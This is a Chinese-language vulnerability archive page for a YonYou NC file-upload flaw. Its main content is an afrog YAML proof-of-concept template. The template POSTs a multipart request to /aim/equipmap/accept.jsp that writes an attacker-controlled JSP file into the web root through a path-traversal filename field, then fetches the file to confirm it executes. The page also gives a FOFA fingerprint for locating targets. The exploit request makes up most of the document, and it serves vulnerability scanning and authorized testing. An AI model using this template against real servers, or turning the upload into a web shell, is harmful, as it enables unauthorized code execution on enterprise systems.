---
title: 'yonyou-nc-accept-upload: YonYou NC Accept Upload'
cve: ''
severity: 高危
type: ''
vendor: yonyou
product: yonyou nc
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-accept-upload.yaml
biupoc_url: https://poc.biu.life/ti/D2q9xtzzIQKkaJT2SWABuLV16wvSkUGpOrYoppOXOKHI2SBUXBsQxZGcPjqxRn22_RJbLUNqc0Rc_srraCj0d6g
references:
- https://www.cnblogs.com/pursue-security/p/17794824.html
- https://stack.chaitin.com/poc/detail/816
- https://github.com/fliggyaa/fscanpoc
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/H4K6/Goby-POC/blob/main/Yonyou_UFIDA_NC_bsh.servlet.BshServlet_rce.json
- https://github.com/j2ekim/YonyouNC_Tip
- https://dev.to/sharon_42e16b8da44dabde6d/critical-file-upload-vulnerability-in-yonyou-u8-cloud-ipfxxfileservice-22k1
---

# yonyou-nc-accept-upload: YonYou NC Accept Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D2q9xtzzIQKkaJT2SWABuLV16wvSkUGpOrYoppOXOKHI2SBUXBsQxZGcPjqxRn22_RJbLUNqc0Rc_srraCj0d6g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou nc
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa：icon_hash="1085941792"

## PoC

```yaml
id: yonyou-nc-accept-upload

info:
  name: YonYou NC Accept Upload
  author: Cuerz
  severity: critical
  verified: true
  description: |
    fofa：icon_hash="1085941792"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzkyMTMwNjU1Mg==&chksm=c184c6a1f6f34fb788437557f0e7708c74b16928e5973772db09b12067f10cf28b108701f67a&idx=1&lang=zh_CN&mid=2247488118&sn=16217c422eafc656df5fcacee9aa2153&token=857848930#rd

set:
    r1: randomLowercase(8)
    r2: randomLowercase(32)
    rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /aim/equipmap/accept.jsp
      headers:
        Cookie: JSESSIONID=33A7E4A8F9A2F3D7EACA2768A172B7F5.server
        Content-Type: multipart/form-data; boundary=--------WebKitFormBoundary{{rboundary}}
      body: "\
          ----------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"file\";filename=\"{{r1}}.txt\"\r\n\
          \r\n\
          <% out.println(\"hello yongyou nc {{r2}}\");%>\r\n\
          ----------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"fname\"\r\n\
          \r\n\
          \\\\webapps\\\\nc_web\\\\{{r1}}.jsp\r\n\
          ----------WebKitFormBoundary{{rboundary}}--\r\n\
          "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{r1}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(r2))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-nc-accept-upload-yonyou-nc-accept-upload.yaml`](../../pocs/2025/2025_yonyou-nc-accept-upload-yonyou-nc-accept-upload.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-accept-upload.yaml
- https://www.cnblogs.com/pursue-security/p/17794824.html
- https://stack.chaitin.com/poc/detail/816
- https://github.com/fliggyaa/fscanpoc
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/H4K6/Goby-POC/blob/main/Yonyou_UFIDA_NC_bsh.servlet.BshServlet_rce.json
- https://github.com/j2ekim/YonyouNC_Tip
- https://dev.to/sharon_42e16b8da44dabde6d/critical-file-upload-vulnerability-in-yonyou-u8-cloud-ipfxxfileservice-22k1
